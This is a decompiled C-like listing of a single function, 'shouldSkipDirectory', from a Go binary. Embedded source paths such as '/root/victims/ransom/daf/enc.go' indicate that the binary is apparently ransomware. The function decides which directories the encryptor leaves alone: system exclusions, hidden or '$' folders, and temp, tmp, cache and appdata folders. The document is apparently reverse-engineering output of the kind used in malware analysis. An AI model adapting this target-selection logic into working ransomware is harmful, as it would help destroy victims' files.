
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).shouldSkipDirectory
   Start: 004db620
   End: 004db7c0 */

void main___EncryptionEngine__shouldSkipDirectory
               (main_EncryptionEngine *param_1,undefined8 param_2,undefined8 param_3)

{
  char extraout_AL;
  undefined8 extraout_RAX;
  undefined8 extraout_RAX_00;
  undefined8 extraout_RAX_01;
  sdword *extraout_RAX_02;
  string *psVar1;
  int iVar2;
  undefined8 extraout_RBX;
  int extraout_RBX_00;
  undefined8 extraout_RBX_01;
  int extraout_RBX_02;
  int extraout_RBX_03;
  int unaff_R14;
  bool bVar3;
  undefined8 uStack0000000000000010;
  undefined8 in_stack_ffffffffffffffc0;
  undefined8 in_stack_ffffffffffffffc8;
  undefined8 in_stack_ffffffffffffffd0;
  int iVar4;
  
  uStack0000000000000010 = param_2;
                    /* /root/victims/ransom/daf/enc.go:495 */
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:495 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:497 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L56}
                        */
  internal_filepathlite_Clean(uStack0000000000000010,param_3);
                    /* /root/victims/ransom/daf/enc.go:498 */
  strings_ToLower(extraout_RAX,extraout_RBX);
  psVar1 = main_systemExclusions.array;
  iVar4 = extraout_RBX_00;
                    /* /root/victims/ransom/daf/enc.go:501 */
  for (iVar2 = main_systemExclusions.len; 0 < iVar2; iVar2 = iVar2 + -1) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L56}
                        */
    internal_filepathlite_Clean(psVar1->str,psVar1->len);
                    /* /root/victims/ransom/daf/enc.go:502 */
    strings_ToLower(extraout_RAX_01,extraout_RBX_01);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/strings/strings.go#L517}
                        */
                    /* /usr/local/go/src/internal/stringslite/strings.go:17 */
                    /* /root/victims/ransom/daf/enc.go:503 */
    if ((extraout_RBX_02 <= iVar4) &&
       (runtime_memequal(in_stack_ffffffffffffffc0,in_stack_ffffffffffffffc8,
                         in_stack_ffffffffffffffd0,(char)iVar4), extraout_AL != '\0')) {
                    /* /root/victims/ransom/daf/enc.go:504 */
      return;
    }
    psVar1 = psVar1 + 1;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L456}
                        */
                    /* /root/victims/ransom/daf/enc.go:501 */
  }
  internal_filepathlite_Base(extraout_RAX_00,iVar4);
                    /* /usr/local/go/src/internal/stringslite/strings.go:17 */
  if (extraout_RBX_03 == 0) {
    bVar3 = false;
  }
  else {
    bVar3 = (char)*extraout_RAX_02 == '.';
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/strings/strings.go#L517}
                        */
                    /* /root/victims/ransom/daf/enc.go:510 */
  if (bVar3) {
    bVar3 = true;
  }
  else {
                    /* /usr/local/go/src/internal/stringslite/strings.go:17 */
    if (extraout_RBX_03 == 0) {
      bVar3 = false;
    }
    else {
      bVar3 = (char)*extraout_RAX_02 == '$';
    }
  }
                    /* /root/victims/ransom/daf/enc.go:511 */
                    /* /root/victims/ransom/daf/enc.go:512 */
                    /* /root/victims/ransom/daf/enc.go:513 */
                    /* /root/victims/ransom/daf/enc.go:514 */
                    /* /root/victims/ransom/daf/enc.go:515 */
  if (((((!bVar3) && ((extraout_RBX_03 != 4 || (*extraout_RAX_02 != 0x706d6574)))) &&
       ((extraout_RBX_03 != 3 ||
        (((short)*extraout_RAX_02 != 0x6d74 || (*(char *)((int)extraout_RAX_02 + 2) != 'p')))))) &&
      ((extraout_RBX_03 != 5 ||
       ((*extraout_RAX_02 != 0x68636163 || ((char)extraout_RAX_02[1] != 'e')))))) &&
     ((extraout_RBX_03 != 7 ||
      (((*extraout_RAX_02 != 0x64707061 || ((short)extraout_RAX_02[1] != 0x7461)) ||
       (*(char *)((int)extraout_RAX_02 + 6) != 'a')))))) {
                    /* /root/victims/ransom/daf/enc.go:519 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:516 */
  return;
}

